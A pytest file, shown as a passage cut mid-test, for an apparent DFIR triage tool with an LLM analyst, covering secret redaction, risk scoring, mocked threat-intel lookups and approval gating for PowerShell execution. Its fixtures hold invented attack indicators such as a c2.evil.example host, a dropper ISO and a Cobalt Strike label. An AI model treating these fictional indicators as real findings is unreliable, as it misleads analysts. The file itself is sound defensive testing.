    assert "Swiss-Army Artifacts" in ctx
    assert "invoice_dropper.iso" in ctx
    assert "News Article 2499" not in ctx
    assert "c2.evil.example" in ctx
    assert "Boot & Session Summary" in ctx
    assert "203.0.113.55" in ctx
    assert "SanDisk Ultra" in ctx
    assert "Unified Super Timeline" in ctx
    assert "Portable RMM staged in Downloads" in ctx

    tight_ctx = ai_analyst.build_full_scan_context(bundle, max_chars=900)
    assert len(tight_ctx) <= 900
    assert "[TRUNCATED to 900 chars]" in tight_ctx


def test_build_full_scan_context_masks_paths_and_preserves_builtin_profiles():
    bundle = {
        "system_info": {
            "os_info": {"hostname": "MASK-HOST", "name": "Windows 11"},
            "defender_exclusions": {
                "paths": [
                    r"C:\Users\alice\AppData\Local\Temp\stage",
                    r"C:\Users\ALICE~1\AppData\Local\Temp\short",
                    r"\Device\HarddiskVolume3\Users\alice\Downloads\tool.exe",
                    r"C:\Users\Public\payload.exe",
                    r"C:\Users\Default User\ntuser.dat",
                ]
            },
        }
    }
    ctx = ai_analyst.build_full_scan_context(bundle)
    assert "alice" not in ctx.lower()
    assert "ALICE~1" not in ctx
    assert r"C:\Users\<REDACTED>\AppData\Local\Temp\stage" in ctx
    assert r"C:\Users\<REDACTED>\AppData\Local\Temp\short" in ctx
    assert r"\Device\HarddiskVolume3\Users\<REDACTED>\Downloads\tool.exe" in ctx
    assert r"C:\Users\Public\payload.exe" in ctx
    assert r"C:\Users\Default User\ntuser.dat" in ctx


def test_build_full_scan_context_strips_secrets():
    bundle = {
        "api_key": "SUPER-SECRET-LLM-KEY",
        "vt_api_key": "SECRET-VT-KEY-999",
        "abuseipdb_api_key": "SECRET-ABUSE-KEY-888",
        "authorization": "Bearer SECRET-BEARER-XYZ",
        "x-apikey": "SECRET-X-APIKEY-777",
        "token": "SECRET-TOKEN-666",
        "system_info": {
            "os_info": {"hostname": "SEC-HOST", "name": "Windows 11"},
            "api_key": "NESTED-SECRET-KEY",
            "token": "NESTED-SECRET-TOKEN",
        },
    }
    ctx = ai_analyst.build_full_scan_context(bundle)
    assert "SEC-HOST" in ctx
    for secret in (
        "SUPER-SECRET-LLM-KEY",
        "SECRET-VT-KEY-999",
        "SECRET-ABUSE-KEY-888",
        "SECRET-BEARER-XYZ",
        "SECRET-X-APIKEY-777",
        "SECRET-TOKEN-666",
        "NESTED-SECRET-KEY",
        "NESTED-SECRET-TOKEN",
    ):
        assert secret not in ctx


def test_build_full_scan_context_handles_missing_and_errored_modules():
    bundle = {
        "system_info": {"_error": True, "message": "WMI timeout"},
        "signature_check": "unavailable",
        "anomaly_scan": None,
        "network_monitor": {"status": "error", "error": "snapshot failed"},
        "web_dns_history": None,
        "event_logs": {"_error": True, "message": "Access denied"},
        "usb_devices": None,
        "super_timeline": {"_error": True, "message": "timeline failed"},
    }
    ctx = ai_analyst.build_full_scan_context(bundle)
    assert "WMI timeout" in ctx
    assert "unavailable" in ctx
    assert "Access denied" in ctx
    assert "timeline failed" in ctx


def test_ai_analyze_with_full_scan_bundle_and_backward_compatibility(monkeypatch):
    from backend.modules import agent_tools

    monkeypatch.setattr(
        agent_tools,
        "hunt_cve_and_exploitation",
        lambda: {
            "status": "online",
            "source": "cisa.gov",
            "kev_catalog_version": "2026.11.26",
            "total_kev_entries": 100,
            "total_matched_products": 0,
            "exploited_count": 0,
            "fetch_error": "",
            "matches": [],
        },
    )

    llm_json = {
        "risk_score": 65,
        "risk_level": "High",
        "executive_summary": "Cross-module correlation identified staged ISO download and unsigned execution.",
        "key_findings": [
            {
                "title": "[Web History + Swiss Artifacts] Staged ISO Download",
                "severity": "High",
                "explanation": "invoice.iso downloaded via Edge correlates with MOTW and unsigned execution.",
                "mitre_techniques": ["T1566.002", "T1204"],
            }
        ],
        "remediation_steps": [{"action": "Quarantine staged ISO and review user profile.", "command_hint": None}],
    }

    def handler(url: str, kwargs: Dict[str, Any]):
        return _DummyResponse(200, {"choices": [{"message": {"content": json.dumps(llm_json)}}]})

    captured = _patch_httpx_post(monkeypatch, handler)

    # 1. With full_scan_bundle (v2.7.3)
    res_full = client.post(
        "/api/v1/ai/analyze",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "model": "gpt-4o-mini",
            "triage_payload": {},
            "full_scan_bundle": {
                "system_info": {"os_info": {"hostname": "CORR-HOST", "name": "Windows 11"}},
                "web_dns_history": {
                    "days_scanned": 7,
                    "detected_browsers": ["Edge"],
                    "entries": [
                        {"title": "invoice.iso", "url": "https://bad.example/invoice.iso", "timestamp": "2026-11-25T10:00:00Z", "browser_name": "Edge", "entry_type": "download"}
                    ],
                    "dns_logs": [],
                },
                "api_key": "LEAK-TEST-SECRET",
            },
            "autonomous_mode": False,
        },
    )
    assert res_full.status_code == 200
    parsed_full = AIAnalyzeResponse.model_validate(res_full.json())
    assert parsed_full.risk_score == 65
    sent_system = captured[0]["json"]["messages"][0]["content"]
    sent_user = captured[0]["json"]["messages"][1]["content"]
    assert "Automated Full-Stack AI Triage Correlation Directive" in sent_system
    assert "CORR-HOST" in sent_user
    assert "invoice.iso" in sent_user
    assert "LEAK-TEST-SECRET" not in sent_user

    # 2. Without full_scan_bundle (100% backward compatible)
    res_legacy = client.post(
        "/api/v1/ai/analyze",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "model": "gpt-4o-mini",
            "triage_payload": {"system_info": {"os_info": {"hostname": "LEGACY-HOST", "name": "Windows 11"}}},
            "autonomous_mode": False,
        },
    )
    assert res_legacy.status_code == 200
    parsed_legacy = AIAnalyzeResponse.model_validate(res_legacy.json())
    assert parsed_legacy.risk_score == 65
    legacy_system = captured[1]["json"]["messages"][0]["content"]
    legacy_user = captured[1]["json"]["messages"][1]["content"]
    assert "Automated Full-Stack AI Triage Correlation Directive" not in legacy_system
    assert "LEGACY-HOST" in legacy_user


def test_v274_directives_include_verify_before_scoring_and_calibrated_rubric():
    analyze_prompt = ai_analyst.DFIR_ANALYZE_SYSTEM_PROMPT
    full_scan_dir = ai_analyst.FULL_SCAN_CORRELATION_DIRECTIVE
    tool_proto = ai_analyst.AUTONOMOUS_TOOL_PROTOCOL
    analyze_dir = ai_analyst.AUTONOMOUS_ANALYZE_DIRECTIVE

    # Verify-before-scoring & baseline Windows / pytest FP awareness
    assert "Verify Before Scoring" in analyze_prompt
    assert "pytest" in analyze_prompt
    assert "PossibleHostsFileHijack" in analyze_prompt
    assert "inspect_hosts_file" in analyze_prompt
    assert "135" in analyze_prompt and "445" in analyze_prompt and "2179" in analyze_prompt
    assert "49664–65535" in analyze_prompt

    # Calibrated 0-20 .. 86-100 scoring rubric
    for band in ("0–20", "21–40", "41–65", "66–85", "86–100"):
        assert band in analyze_prompt, f"Missing calibrated score band {band}"

    # Full Scan correlation directive & Autonomous tool protocol
    assert "Verify Before Scoring" in full_scan_dir
    assert "inspect_hosts_file" in full_scan_dir
    assert "inspect_hosts_file" in tool_proto
    assert "Get-Content" in tool_proto
    assert "Get-ScheduledTask" in tool_proto
    assert "inspect_hosts_file" in analyze_dir


def test_v274_risk_score_preserves_low_score_without_inflation_and_clamps_bounds(monkeypatch):
    # Low AI-returned risk_score (e.g. 15) must be preserved without artificial inflation
    clean_json = json.dumps(
        {
            "risk_score": 15,
            "risk_level": "Low",
            "executive_summary": "Host is clean; Defender 1116 was a verified pytest false positive. Score 15 reflects baseline hygiene only.",
            "key_findings": [],
            "remediation_steps": [],
        }
    )
    res_low = ai_analyst._parse_analysis_json(clean_json, "openai", "gpt-4o-mini")
    assert res_low.risk_score == 15
    assert res_low.risk_level == "Low"

    # Out-of-range scores must still clamp defensively to 0..100
    under_json = json.dumps(
        {
            "risk_score": -12,
            "risk_level": "Low",
            "executive_summary": "Underflow clamp test.",
            "key_findings": [],
            "remediation_steps": [],
        }
    )
    over_json = json.dumps(
        {
            "risk_score": 150,
            "risk_level": "Critical",
            "executive_summary": "Overflow clamp test.",
            "key_findings": [],
            "remediation_steps": [],
        }
    )
    assert ai_analyst._parse_analysis_json(under_json, "openai", "gpt-4o-mini").risk_score == 0
    assert ai_analyst._parse_analysis_json(over_json, "openai", "gpt-4o-mini").risk_score == 100


def test_v274_autonomous_tool_loop_dispatches_inspect_hosts_file(monkeypatch):
    import builtins
    import io
    from backend.modules import agent_tools

    real_open = builtins.open

    def fake_open(path, *args, **kwargs):
        if str(path) == agent_tools.HOSTS_FILE_PATH:
            return io.StringIO("127.0.0.1 localhost\n")
        return real_open(path, *args, **kwargs)

    monkeypatch.setattr(builtins, "open", fake_open)

    turns = {"n": 0}

    def handler(url: str, kwargs: Dict[str, Any]):
        turns["n"] += 1
        if turns["n"] == 1:
            return _DummyResponse(
                200,
                {
                    "choices": [
                        {
                            "message": {
                                "content": json.dumps(
                                    {"tool_call": {"name": "inspect_hosts_file", "arguments": {}}}
                                )
                            }
                        }
                    ]
                },
            )
        return _DummyResponse(
            200,
            {
                "choices": [
                    {
                        "message": {
                            "content": json.dumps(
                                {
                                    "risk_score": 12,
                                    "risk_level": "Low",
                                    "executive_summary": "Verified hosts file is clean (127.0.0.1 localhost only). Assigned 12/100.",
                                    "key_findings": [],
                                    "remediation_steps": [],
                                }
                            )
                        }
                    }
                ]
            },
        )

    _patch_httpx_post(monkeypatch, handler)

    res = client.post(
        "/api/v1/ai/analyze",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "model": "gpt-4o-mini",
            "triage_payload": {},
            "autonomous_mode": True,
        },
    )
    assert res.status_code == 200
    parsed = AIAnalyzeResponse.model_validate(res.json())
    assert parsed.risk_score == 12
    assert parsed.risk_level == "Low"
    assert len(parsed.tool_trace) == 1
    assert parsed.tool_trace[0].tool_name == "inspect_hosts_file"
    assert parsed.tool_trace[0].status == "ok"
    assert "clean" in parsed.tool_trace[0].summary.lower()


def test_v275_check_hash_virustotal_offline_and_cap(monkeypatch):
    from backend.modules import agent_tools

    valid_hash = "a" * 64
    # 1. Invalid hash format
    bad = agent_tools.check_hash_virustotal("not-a-sha256", ti_context={"vt_api_key": "vt-secret"})
    assert bad["status"] == "invalid_hash"

    # 2. Missing RAM key -> not_configured
    no_key = agent_tools.check_hash_virustotal(valid_hash, ti_context={})
    assert no_key == {"status": "not_configured", "sha256": valid_hash}

    # 3. Mocked VT v3 response + max-5 cap + zero key leakage
    calls: List[str] = []
    secret_key = "vt-ephemeral-super-secret-999"

    class _FakeVTClient:
        def __init__(self, *args, **kwargs):
            pass

        def __enter__(self):
            return self

        def __exit__(self, exc_type, exc, tb):
            return False

        def get(self, url, headers=None, **kwargs):
            assert headers.get("x-apikey") == secret_key
            calls.append(url)
            if url.endswith("b" * 64):
                return _DummyResponse(404, {})
            if url.endswith("c" * 64):
                return _DummyResponse(429, {})
            return _DummyResponse(
                200,
                {
                    "data": {
                        "attributes": {
                            "last_analysis_stats": {
                                "malicious": 18,
                                "suspicious": 2,
                                "harmless": 40,
                                "undetected": 10,
                            },
                            "reputation": -55,
                            "popular_threat_classification": {
                                "suggested_threat_label": "trojan.cobaltstrike/beacon"
                            },
                        }
                    }
                },
            )

    monkeypatch.setattr(agent_tools.httpx, "Client", _FakeVTClient)

    ti_ctx: Dict[str, Any] = {"vt_api_key": secret_key}
    res1 = agent_tools.check_hash_virustotal("a" * 64, ti_context=ti_ctx)
    assert res1["status"] == "ok"
    assert res1["malicious"] == 18
    assert res1["suspicious"] == 2
    assert res1["harmless"] == 40
    assert res1["undetected"] == 10
    assert res1["reputation"] == -55
    assert res1["popular_threat_label"] == "trojan.cobaltstrike/beacon"
    assert secret_key not in json.dumps(res1)

    assert agent_tools.check_hash_virustotal("b" * 64, ti_context=ti_ctx)["status"] == "not_found"
    assert agent_tools.check_hash_virustotal("c" * 64, ti_context=ti_ctx)["status"] == "rate_limited"
    assert agent_tools.check_hash_virustotal("d" * 64, ti_context=ti_ctx)["status"] == "ok"
    assert agent_tools.check_hash_virustotal("e" * 64, ti_context=ti_ctx)["status"] == "ok"

    # 6th unique hash hits per-analysis cap of 5
    capped = agent_tools.check_hash_virustotal("f" * 64, ti_context=ti_ctx)
    assert capped["status"] == "rate_limit_cap_reached"
    assert len(calls) == 5


def test_v275_check_ip_abuseipdb_private_rejection_and_cap(monkeypatch):
    from backend.modules import agent_tools

    # 1. Private & loopback IPs strictly rejected before any HTTP call
    for non_pub in ("192.168.1.10", "127.0.0.1", "10.0.0.5", "169.254.1.1"):
        res = agent_tools.check_ip_abuseipdb(non_pub, ti_context={"abuseipdb_api_key": "abuse-key"})
        assert res["status"] == "skipped_non_public_ip"

    # 2. Missing key -> not_configured
    no_key = agent_tools.check_ip_abuseipdb("8.8.8.8", ti_context={})
    assert no_key == {"status": "not_configured", "ip": "8.8.8.8"}

    # 3. Mocked AbuseIPDB v2 response + max-5 cap + zero key leakage
    secret_key = "abuse-ephemeral-super-secret-777"
    calls: List[str] = []

    class _FakeAbuseClient:
        def __init__(self, *args, **kwargs):
            pass

        def __enter__(self):
            return self

        def __exit__(self, exc_type, exc, tb):
            return False

        def get(self, url, params=None, headers=None, **kwargs):
            assert headers.get("Key") == secret_key
            assert params.get("maxAgeInDays") == "90"
            calls.append(params.get("ipAddress", ""))
            return _DummyResponse(
                200,
                {
                    "data": {
                        "abuseConfidenceScore": 92,
                        "totalReports": 41,
                        "countryCode": "NL",
                        "isp": "Bulletproof Hosting Ltd",
                        "usageType": "Data Center/Web Hosting/Transit",
                        "domain": "badhost.example",
                    }
                },
            )

    monkeypatch.setattr(agent_tools.httpx, "Client", _FakeAbuseClient)

    ti_ctx: Dict[str, Any] = {"abuseipdb_api_key": secret_key}
    res = agent_tools.check_ip_abuseipdb("93.184.216.1", ti_context=ti_ctx)
    assert res["status"] == "ok"
    assert res["abuse_confidence_score"] == 92
    assert res["total_reports"] == 41
    assert res["country_code"] == "NL"
    assert res["isp"] == "Bulletproof Hosting Ltd"
    assert secret_key not in json.dumps(res)

    for octet in (2, 3, 4, 5):
        assert agent_tools.check_ip_abuseipdb(f"93.184.216.{octet}", ti_context=ti_ctx)["status"] == "ok"

    # 6th unique public IP hits cap of 5
    capped = agent_tools.check_ip_abuseipdb("93.184.216.6", ti_context=ti_ctx)
    assert capped["status"] == "rate_limit_cap_reached"
    assert len(calls) == 5


def test_v275_hunt_cve_and_exploitation_offline_and_mocked_kev(monkeypatch):
    from backend.modules import agent_tools

    # 1. Offline / unreachable CISA KEV -> graceful offline status
    monkeypatch.setattr(agent_tools, "_CISA_KEV_RAM_CACHE", None)

    class _OfflineClient:
        def __init__(self, *args, **kwargs):
            pass

        def __enter__(self):
            return self

        def __exit__(self, exc_type, exc, tb):
            return False

        def get(self, *args, **kwargs):
            raise httpx.ConnectError("Air-gapped network unreachable")

    monkeypatch.setattr(agent_tools.httpx, "Client", _OfflineClient)
    off = agent_tools.hunt_cve_and_exploitation()
    assert off["status"] == "offline"
    assert off["matches"] == []
    assert "offline" in off.get("note", "").lower()
    assert off.get("fetch_error")
    assert "unreachable" in off["fetch_error"].lower()

    # 2. Online mocked CISA KEV JSON + mocked local inventory + mocked post-exploitation trace
    mock_kev = {
        "catalogVersion": "2026.11.26",
        "vulnerabilities": [
            {
                "cveID": "CVE-2023-38831",
                "vendorProject": "RARLAB",
                "product": "WinRAR",
                "knownRansomwareCampaignUse": "Known",
            },
            {
                "cveID": "CVE-2024-6387",
                "vendorProject": "OpenBSD",
                "product": "OpenSSH",
                "knownRansomwareCampaignUse": "Unknown",
            },
            {
                "cveID": "CVE-2024-0001",
                "vendorProject": "Microsoft",
                "product": "Microsoft Windows Server",
                "knownRansomwareCampaignUse": "Unknown",
            },
        ],
    }
    monkeypatch.setattr(agent_tools, "_CISA_KEV_RAM_CACHE", mock_kev)
    monkeypatch.setattr(
        agent_tools,
        "_collect_installed_software",
        lambda: [
            {"name": "WinRAR 6.22 (64-bit)", "version": "6.22.0"},
            {"name": "Microsoft Visual C++ 2022 Redistributable", "version": "14.38"},
        ],
    )
    monkeypatch.setattr(
        agent_tools,
        "_collect_exposed_listening_services",
        lambda: [{"process_name": "sshd.exe", "pid": 900, "port": 22, "bind_ip": "0.0.0.0"}],
    )
    monkeypatch.setattr(
        agent_tools,
        "_collect_recent_crash_exploit_events",
        lambda hours=72: [
            {
                "id": 1000,
                "log": "Application",
                "time": "2026-11-26T10:00:00Z",
                "message": r"Faulting application name: WinRAR.exe in C:\Users\alice\Downloads\archive.rar",
            }
        ],
    )
    monkeypatch.setattr(
        agent_tools,
        "_collect_running_process_tree_and_conns",
        lambda: (
            [
                {"pid": 500, "ppid": 100, "name": "WinRAR.exe", "exe": r"C:\Program Files\WinRAR\WinRAR.exe"},
                {"pid": 501, "ppid": 500, "name": "powershell.exe", "exe": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"},
                {"pid": 900, "ppid": 100, "name": "sshd.exe", "exe": r"C:\Windows\System32\OpenSSH\sshd.exe"},
            ],
            {},
        ),
    )

    res = agent_tools.hunt_cve_and_exploitation()
    assert res["status"] == "online"
    assert res["kev_catalog_version"] == "2026.11.26"
    assert res["total_kev_entries"] == 3
    assert res["exploited_count"] == 1
    assert res["source"] in ("cisa.gov", "cisa-github-mirror")
    products = {m["product"]: m for m in res["matches"]}
    # WinRAR matched with exploitation evidence & masked username
    assert "WinRAR 6.22 (64-bit)" in products
    winrar_match = products["WinRAR 6.22 (64-bit)"]
    assert "CVE-2023-38831" in winrar_match["cve_ids"]
    assert winrar_match["ransomware_campaign_use"] == "Known"
    assert winrar_match["exploitation_evidence_found"] is True
    assert any("powershell.exe" in ind for ind in winrar_match["exploitation_indicators"])
    assert r"Users\alice" not in json.dumps(winrar_match)

    # OpenSSH listening service matched with exposed port 22, unexploited
    assert "sshd.exe" in products
    assert products["sshd.exe"]["exposed_port"] == 22
    assert products["sshd.exe"]["exploitation_evidence_found"] is False

    # Generic Microsoft Windows Server KEV entry must NOT falsely match Visual C++ Redistributable
    assert "Microsoft Visual C++ 2022 Redistributable" not in products
    monkeypatch.setattr(agent_tools, "_CISA_KEV_RAM_CACHE", None)


def test_v275_ai_analyze_separates_vulnerability_exposure_and_threat_intel(monkeypatch):
    llm_json = {
        "risk_score": 15,
        "risk_level": "Low",
        "executive_summary": "No active compromise detected. Unexploited WinRAR KEV entry listed separately for patching.",
        "key_findings": [],
        "remediation_steps": [],
        "vulnerability_exposure": [
            {
                "component": "WinRAR 6.22",
                "cve_ids": ["CVE-2023-38831"],
                "exposure_type": "Installed Software",
                "exploitation_detected": False,
                "evidence_detail": "No crash logs or suspicious child processes observed.",
                "remediation": "Upgrade WinRAR to >= 7.01.",
            }
        ],
        "threat_intel_checks": [
            {
                "indicator_type": "ip",
                "indicator": "198.51.100.44",
                "provider": "AbuseIPDB",
                "verdict": "Clean",
                "detail": "0% abuse confidence (0 reports)",
            }
        ],
    }

    def handler(url: str, kwargs: Dict[str, Any]):
        return _DummyResponse(200, {"choices": [{"message": {"content": json.dumps(llm_json)}}]})

    _patch_httpx_post(monkeypatch, handler)

    res = client.post(
        "/api/v1/ai/analyze",
        json={
            "provider": "openai",
            "api_key": "fake-key",
            "triage_payload": {},
            "autonomous_mode": False,
        },
    )
    assert res.status_code == 200
    body = res.json()
    assert body["risk_score"] == 15
    assert body["risk_level"] == "Low"
    assert len(body["vulnerability_exposure"]) == 1
    assert body["vulnerability_exposure"][0]["component"] == "WinRAR 6.22"
    assert body["vulnerability_exposure"][0]["exploitation_detected"] is False
    assert len(body["threat_intel_checks"]) == 1
    assert body["threat_intel_checks"][0]["provider"] == "AbuseIPDB"


def test_v275_kev_fetch_headers_github_fallback_and_both_fail(monkeypatch):
    from backend.modules import agent_tools

    # Reset RAM cache before each scenario
    monkeypatch.setattr(agent_tools, "_CISA_KEV_RAM_CACHE", None)
    monkeypatch.setattr(agent_tools, "_CISA_KEV_RAM_SOURCE", "")
    monkeypatch.setattr(agent_tools, "_collect_installed_software", lambda: [])
    monkeypatch.setattr(agent_tools, "_collect_exposed_listening_services", lambda: [])

    # Scenario 1: Primary cisa.gov returns HTTP 403 -> automatic fallback to official CISA GitHub mirror
    seen_calls: List[Dict[str, Any]] = []
    seen_timeouts: List[Any] = []

    class _Fallback403Client:
        def __init__(self, *args, **kwargs):
            seen_timeouts.append(kwargs.get("timeout"))

        def __enter__(self):
            return self

        def __exit__(self, exc_type, exc, tb):
            return False

        def get(self, url, headers=None, **kwargs):
            seen_calls.append({"url": url, "headers": dict(headers or {})})
            if "cisa.gov" in url:
                return _DummyResponse(403, {})
            return _DummyResponse(
                200,
                {
                    "catalogVersion": "2026.11.26",
                    "vulnerabilities": [
                        {
                            "cveID": "CVE-2023-38831",
                            "vendorProject": "RARLAB",
                            "product": "WinRAR",
                            "knownRansomwareCampaignUse": "Known",
                        }
                    ],
                },
            )

    monkeypatch.setattr(agent_tools.httpx, "Client", _Fallback403Client)
    res_fb = agent_tools.hunt_cve_and_exploitation()
    assert res_fb["status"] == "online"
    assert res_fb["source"] == "cisa-github-mirror"
    assert res_fb["kev_catalog_version"] == "2026.11.26"
    assert res_fb["total_kev_entries"] == 1
    assert res_fb["total_matched_products"] == 0
    assert res_fb["exploited_count"] == 0
    assert res_fb["fetch_error"] == ""
    assert len(seen_calls) == 2
    assert seen_calls[0]["url"] == agent_tools._CISA_KEV_URL
    assert seen_calls[1]["url"] == agent_tools._CISA_KEV_GITHUB_FALLBACK_URL
    for call in seen_calls:
        assert "DFIR-Triage/2.7.5" in call["headers"].get("User-Agent", "")
        assert call["headers"].get("Accept") == "application/json"
    assert all(t == 15.0 for t in seen_timeouts)

    # Cached in RAM: second call makes zero extra HTTP requests
    res_cached = agent_tools.hunt_cve_and_exploitation()
    assert res_cached["status"] == "online"
    assert res_cached["source"] == "cisa-github-mirror"
    assert len(seen_calls) == 2

    # Scenario 2: Primary times out AND GitHub mirror returns HTTP 503 -> honest offline + fetch_error
    monkeypatch.setattr(agent_tools, "_CISA_KEV_RAM_CACHE", None)
    monkeypatch.setattr(agent_tools, "_CISA_KEV_RAM_SOURCE", "")

    class _BothFailClient:
        def __init__(self, *args, **kwargs):
            pass

        def __enter__(self):
            return self

        def __exit__(self, exc_type, exc, tb):
            return False

        def get(self, url, headers=None, **kwargs):
            if "cisa.gov" in url:
                raise httpx.TimeoutException("Read timed out")
            return _DummyResponse(503, {})

    monkeypatch.setattr(agent_tools.httpx, "Client", _BothFailClient)
    res_off = agent_tools.hunt_cve_and_exploitation()
    assert res_off["status"] == "offline"
    assert "Timeout" in res_off["fetch_error"]
    assert "HTTP 503" in res_off["fetch_error"]
    assert res_off["matches"] == []
    assert res_off["exploited_count"] == 0
    monkeypatch.setattr(agent_tools, "_CISA_KEV_RAM_CACHE", None)
    monkeypatch.setattr(agent_tools, "_CISA_KEV_RAM_SOURCE", "")


def test_v275_full_scan_deterministically_runs_kev_and_attaches_kev_audit(monkeypatch):
    from backend.modules import agent_tools

    kev_called = {"n": 0}

    def fake_kev_hunt():
        kev_called["n"] += 1
        return {
            "status": "online",
            "source": "cisa.gov",
            "kev_catalog_version": "2026.11.26",
            "total_kev_entries": 1240,
            "total_matched_products": 0,
            "exploited_count": 0,
            "fetch_error": "",
            "matches": [],
        }

    monkeypatch.setattr(agent_tools, "hunt_cve_and_exploitation", fake_kev_hunt)

    llm_json = {
        "risk_score": 12,
        "risk_level": "Low",
        "executive_summary": "Full scan clean; deterministic CISA KEV audit found 0 matched products and 0 exploitation traces.",
        "key_findings": [],
        "remediation_steps": [],
        "vulnerability_exposure": [],
        "threat_intel_checks": [],
    }

    def handler(url: str, kwargs: Dict[str, Any]):
        return _DummyResponse(200, {"choices": [{"message": {"content": json.dumps(llm_json)}}]})

    captured = _patch_httpx_post(monkeypatch, handler)

    res = client.post(
        "/api/v1/ai/analyze",
        json={
            "provider": "openai",
            "api_key": "fake-key",
            "triage_payload": {},
            "full_scan_bundle": {"system_info": {"os_info": {"hostname": "CLEAN-HOST"}}},
            "autonomous_mode": False,
        },
    )
    assert res.status_code == 200
    assert kev_called["n"] == 1
    body = res.json()
    assert body["risk_score"] == 12
    assert body["risk_level"] == "Low"
    assert isinstance(body["kev_audit"], dict)
    assert body["kev_audit"]["status"] == "online"
    assert body["kev_audit"]["kev_catalog_version"] == "2026.11.26"
    assert body["kev_audit"]["total_matched_products"] == 0
    assert body["kev_audit"]["exploited_count"] == 0

    # Verify LLM prompt received the compact CISA KEV audit summary
    sent_payload = json.dumps(captured[0]["json"])
    assert "Deterministic CISA KEV" in sent_payload
    assert "2026.11.26" in sent_payload


def test_execute_approved_powershell_guards_and_mocked_execution(monkeypatch):
    import subprocess
    from backend import main as main_module
    from backend.modules import agent_tools

    # 1. Rejects approved=False, missing approved, empty/whitespace command, and >4000 char command
    res_unapproved = client.post(
        "/api/v1/ai/execute-approved-powershell",
        json={"command": "Get-Date", "approved": False},
    )
    assert res_unapproved.status_code == 400

    res_missing_approved = client.post(
        "/api/v1/ai/execute-approved-powershell",
        json={"command": "Get-Date"},
    )
    assert res_missing_approved.status_code == 400

    res_empty = client.post(
        "/api/v1/ai/execute-approved-powershell",
        json={"command": "   \t\n  ", "approved": True},
    )
    assert res_empty.status_code == 400

    res_too_long = client.post(
        "/api/v1/ai/execute-approved-powershell",
        json={"command": "Get-Date # " + ("x" * 4001), "approved": True},
    )
    assert res_too_long.status_code == 400

    # 2. Mocked success path
    captured_calls: List[Dict[str, Any]] = []

    def fake_run_success(cmd, **kwargs):
        captured_calls.append({"cmd": cmd, "kwargs": kwargs})
        return subprocess.CompletedProcess(
            args=cmd,
            returncode=0,
            stdout="HostName: DFIR-LAB\n",
            stderr="",
        )

    monkeypatch.setattr(main_module.subprocess, "run", fake_run_success)
    res_ok = client.post(
        "/api/v1/ai/execute-approved-powershell",
        json={"command": "Get-MpPreference", "approved": True},
    )
    assert res_ok.status_code == 200
    body_ok = res_ok.json()
    assert body_ok["success"] is True
    assert body_ok["returncode"] == 0
    assert body_ok["stdout"] == "HostName: DFIR-LAB\n"
    assert body_ok["stderr"] == ""
    assert body_ok["timed_out"] is False
    assert isinstance(body_ok["duration_ms"], int) and body_ok["duration_ms"] >= 0
    assert body_ok["message"]
    assert len(captured_calls) == 1
    assert captured_calls[0]["cmd"] == [
        "powershell.exe",
        "-NoProfile",
        "-NonInteractive",
        "-Command",
        "Get-MpPreference",
    ]
    assert "-ExecutionPolicy" not in captured_calls[0]["cmd"]
    assert "Bypass" not in captured_calls[0]["cmd"]
    assert captured_calls[0]["kwargs"]["shell"] is False
    assert captured_calls[0]["kwargs"]["timeout"] == 30

    # 3. Mocked TimeoutExpired path (clean JSON, no HTTP 500)
    def fake_run_timeout(cmd, **kwargs):
        raise subprocess.TimeoutExpired(cmd=cmd, timeout=30, output="partial out", stderr="partial err")

    monkeypatch.setattr(main_module.subprocess, "run", fake_run_timeout)
    res_to = client.post(
        "/api/v1/ai/execute-approved-powershell",
        json={"command": "Get-WinEvent -LogName Security", "approved": True},
    )
    assert res_to.status_code == 200
    body_to = res_to.json()
    assert body_to["success"] is False
    assert body_to["timed_out"] is True
    assert body_to["returncode"] is None
    assert "partial out" in body_to["stdout"]
    assert "partial err" in body_to["stderr"]
    assert "timed out" in body_to["message"].lower()

    # 4. Oversized stdout (>20,000 chars) truncated cleanly
    def fake_run_large(cmd, **kwargs):
        return subprocess.CompletedProcess(
            args=cmd,
            returncode=0,
            stdout="A" * 25000,
            stderr="",
        )

    monkeypatch.setattr(main_module.subprocess, "run", fake_run_large)
    res_large = client.post(
        "/api/v1/ai/execute-approved-powershell",
        json={"command": "Get-Process", "approved": True},
    )
    assert res_large.status_code == 200
    body_large = res_large.json()
    assert body_large["success"] is True
    assert body_large["stdout"].endswith("\n... [truncated]")
    assert len(body_large["stdout"]) == 20000 + len("\n... [truncated]")

    # 5. Confirm execute_approved_powershell is NEVER exposed in agent_tools LLM callable registry
    assert "execute_approved_powershell" not in agent_tools.READ_ONLY_TOOL_REGISTRY
    assert "post_ai_execute_approved_powershell" not in agent_tools.READ_ONLY_TOOL_REGISTRY
    assert all("powershell" not in name.lower() for name in agent_tools.READ_ONLY_TOOL_REGISTRY)
    rejected = agent_tools.execute_read_only_tool("execute_approved_powershell", {"command": "whoami"})
    assert "error" in rejected


def test_full_scan_ai_output_token_limit_is_8192_for_gemini_and_other_providers(monkeypatch):
    valid_json = json.dumps(
        {
            "risk_score": 12,
            "risk_level": "Low",
            "executive_summary": "Clean host telemetry.",
            "key_findings": [],
            "remediation_steps": [],
            "vulnerability_exposure": [],
            "threat_intel_checks": [],
        }
    )

    def handler(url: str, kwargs: Dict[str, Any]):
        if "generativelanguage.googleapis.com" in url:
            return _DummyResponse(
                200,
                {"candidates": [{"content": {"parts": [{"text": valid_json}]}}]},
            )
        if "api.openai.com" in url:
            return _DummyResponse(
                200,
                {"choices": [{"message": {"content": valid_json}}]},
            )
        if "api.anthropic.com" in url:
            return _DummyResponse(
                200,
                {"content": [{"type": "text", "text": valid_json}]},
            )
        return _DummyResponse(404, {"error": "unexpected url"})

    monkeypatch.setattr(ai_analyst, "_run_deterministic_kev_audit", lambda: {"status": "offline", "matches": []})
    captured = _patch_httpx_post(monkeypatch, handler)

    # Gemini Full Scan (autonomous_mode=True)
    res_g = client.post(
        "/api/v1/ai/analyze",
        json={
            "provider": "gemini",
            "api_key": "fake-gemini-key",
            "language": "tr",
            "autonomous_mode": True,
            "full_scan_bundle": {"system_info": {"status": "ok"}},
        },
    )
    assert res_g.status_code == 200
    assert captured[0]["json"]["generationConfig"]["maxOutputTokens"] >= 8192

    # OpenAI Full Scan (autonomous_mode=False)
    res_o = client.post(
        "/api/v1/ai/analyze",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "language": "en",
            "autonomous_mode": False,
            "full_scan_bundle": {"system_info": {"status": "ok"}},
        },
